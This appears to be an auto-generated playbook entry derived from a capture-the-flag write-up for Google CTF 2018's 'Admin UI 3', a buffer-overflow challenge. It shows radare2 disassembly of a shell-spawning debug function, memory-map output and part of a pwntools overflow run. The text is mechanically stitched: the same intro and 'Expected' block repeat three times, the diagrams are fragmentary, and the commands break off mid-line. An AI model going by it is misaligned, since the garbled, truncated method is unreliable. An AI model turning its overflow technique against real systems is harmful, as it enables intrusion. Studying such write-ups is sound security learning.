# ADMIN UI 3

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2B6310C3955F1B1`
> Repository: Dvd848/CTFs
> Original path: 2018_GoogleCTF_BQ/Admin_UI_3.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI_3.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018 GoogleCTF BQ
**Difficulty:** 

## Description

The code quality here is terrible. Even the temperature scale is measured in "Kevins". Just bad Q/A all around here. If they choose to measure in Kevins rather than Kelvins, then it's a sure bet that they can't handle their memory properly. It looks like this also controls the SmartFridge2000 internal temperature for that whole home "just-works" experience.

## Concept

The code quality here is terrible. Even the temperature scale is measured in "Kevins". Just bad Q/A all around here. If they choose to measure in Kevins rather than Kelvins, then it's a sure bet that they can't handle their memory properly. It looks like this also controls the SmartFridge2000 internal temperature for that whole home "just-works" experience.

## Objective

Reproduce the documented solution for ADMIN UI 3 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution:
- Solution: (command 2)
- Solution: (command 3)

## Tools

python, pwntools, file, radare2

## Phases

### exploitation: Solution:

Ok, so based on our progress from Admin UI 2, we're authenticated. What can we do now? Here's an overview of the sym.command_line function which gets called once we're authenticated: It basically supports several commands: quit version shell echo debug Obviously shell looks like a good place to start, but is protected by some basic boolean check: debug gives us some useful information for an attack: Notice how debug provides us with the address of obj.cmds_executed: cmds executed=0x41616134->1 U

Documented artifact:
.--------------------.
                                       | [0x4141428e]       |
                                       `--------------------'
                                           v
                                           |
                                       .---'
    .----------------------------------------------.
    |.-------------------------------------------. |
    ||                                 |       .-|-|--------------------------------------------------------------------------------------------------------------------------------------.
    ||.--------------------------------------. | | |                                                                                                                                      |
    |||.-----------------------------------. | | | |                                                                                                                                      |
    ||||

**Expected:** [0x41414150]> fs symbols
[0x41414150]> f~obj.cmds_executed,obj.shell_enabled
0x41616134 4 obj.cmds_executed
0x41616138 1 obj.shell_enabled
...
[0x4141428e]> s sym.debug_shell
[0x41414227]> pdf
/ (fcn) sym.debug_shell 19
|   sym.debug_shell ();
|           ; CALL XREF from sym.command_line (0x41414349)
|           0x41414227      55             push rbp
|           0x41414228      4889e5         mov rbp, rsp
|           0x4141422b      488d3d310800.  lea rdi, str.bin_sh         ; 0x41414a63 ; "/bin/sh"
|           0x41414232      e8a9c8febe     call sym.imp.system         ; int system(const char *string)
|           0x41414237      90             nop
|           0x41414238      5d             pop rbp
\           0x41414239      c3             ret
[0x41414227]>
...
root@kali:/media/sf_CTFs/google/adminui2# python exploit2.py
[+] Starting local process './admin_ui_2': pid 2890
[*] Requesting service with Password1: <REDACTED_FLAG>, Password2: aaaabaaacaaadaaaeaaafaaagaaahaaaiaa
[*] Sending command: aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaa (61616161616161616261616161616161636161616161616164616161616161616561616161616

### exploitation: Solution: (command 2)

Ok, so based on our progress from Admin UI 2, we're authenticated. What can we do now? Here's an overview of the sym.command_line function which gets called once we're authenticated: It basically supports several commands: quit version shell echo debug Obviously shell looks like a good place to start, but is protected by some basic boolean check: debug gives us some useful information for an attack: Notice how debug provides us with the address of obj.cmds_executed: cmds executed=0x41616134->1 U

Documented artifact:
|                                          
                                                                                               .--------------------------------------------. 
                                                                                               |  0x4141432a [gn]                           | 
                                                                                               | ; [0x41616138:1]=0                         | 
                                                                                               | movzx eax, byte [obj.shell_enabled]        | 
                                                                                               | xor eax, 1                                 | 
                                                                                               | test al, al                                |

**Expected:** [0x41414150]> fs symbols
[0x41414150]> f~obj.cmds_executed,obj.shell_enabled
0x41616134 4 obj.cmds_executed
0x41616138 1 obj.shell_enabled
...
[0x4141428e]> s sym.debug_shell
[0x41414227]> pdf
/ (fcn) sym.debug_shell 19
|   sym.debug_shell ();
|           ; CALL XREF from sym.command_line (0x41414349)
|           0x41414227      55             push rbp
|           0x41414228      4889e5         mov rbp, rsp
|           0x4141422b      488d3d310800.  lea rdi, str.bin_sh         ; 0x41414a63 ; "/bin/sh"
|           0x41414232      e8a9c8febe     call sym.imp.system         ; int system(const char *string)
|           0x41414237      90             nop
|           0x41414238      5d             pop rbp
\           0x41414239      c3             ret
[0x41414227]>
...
root@kali:/media/sf_CTFs/google/adminui2# python exploit2.py
[+] Starting local process './admin_ui_2': pid 2890
[*] Requesting service with Password1: <REDACTED_FLAG>, Password2: aaaabaaacaaadaaaeaaafaaagaaahaaaiaa
[*] Sending command: aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaa (61616161616161616261616161616161636161616161616164616161616161616561616161616

### exploitation: Solution: (command 3)

Ok, so based on our progress from Admin UI 2, we're authenticated. What can we do now? Here's an overview of the sym.command_line function which gets called once we're authenticated: It basically supports several commands: quit version shell echo debug Obviously shell looks like a good place to start, but is protected by some basic boolean check: debug gives us some useful information for an attack: Notice how debug provides us with the address of obj.cmds_executed: cmds executed=0x41616134->1 U

Documented artifact:
> Debug data dump:
 pid=1 cmds executed=0x41616134->1 Mappings:
00400000-00401000 r-xp 00000000 08:01 534875                             /home/user/main
41414000-41415000 r-xp 00014000 08:01 534875                             /home/user/main
41615000-41616000 r--p 00015000 08:01 534875                             /home/user/main
41616000-41617000 rw-p 00016000 08:01 534875                             /home/user/main
42533000-42565000 rw-p 00000000 00:00 0                                  [heap]
7f8471c8e000-7f8471e4e000 r-xp 00000000 08:01 537787                     /lib/x86_64-linux-gnu/libc-2.23.so
7f8471e4e000-7f847204e000 ---p 001c0000 08:01 537787                     /lib/x86_64-linux-gnu/libc-2.23.so
7f847204e000-7f8472052000 r--p 001c0000 08:01 537787                     /lib/x86_64-linux-gnu/libc-2.23.so
7f8472052000-7f8472054000 rw-p 001c4000 08:01 537787                     /lib/x86_64-linux-gnu/libc-2.23.so
7f8472054000-7f8472058000 rw-p 00000000 00:00

**Expected:** [0x41414150]> fs symbols
[0x41414150]> f~obj.cmds_executed,obj.shell_enabled
0x41616134 4 obj.cmds_executed
0x41616138 1 obj.shell_enabled
...
[0x4141428e]> s sym.debug_shell
[0x41414227]> pdf
/ (fcn) sym.debug_shell 19
|   sym.debug_shell ();
|           ; CALL XREF from sym.command_line (0x41414349)
|           0x41414227      55             push rbp
|           0x41414228      4889e5         mov rbp, rsp
|           0x4141422b      488d3d310800.  lea rdi, str.bin_sh         ; 0x41414a63 ; "/bin/sh"
|           0x41414232      e8a9c8febe     call sym.imp.system         ; int system(const char *string)
|           0x41414237      90             nop
|           0x41414238      5d             pop rbp
\           0x41414239      c3             ret
[0x41414227]>
...
root@kali:/media/sf_CTFs/google/adminui2# python exploit2.py
[+] Starting local process './admin_ui_2': pid 2890
[*] Requesting service with Password1: <REDACTED_FLAG>, Password2: aaaabaaacaaadaaaeaaafaaagaaahaaaiaa
[*] Sending command: aaaaaaaabaaaaaaacaaaaaaadaaaaaaaeaaaaaaafaaaaaaagaaaaaaahaaaaaaaiaaaaaaajaaaaaaakaaaaaaalaaaaaaamaaa (61616161616161616261616161616161636161616161616164616161616161616561616161616

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_GoogleCTF_BQ/Admin_UI_3.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_GoogleCTF_BQ/Admin_UI_3.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
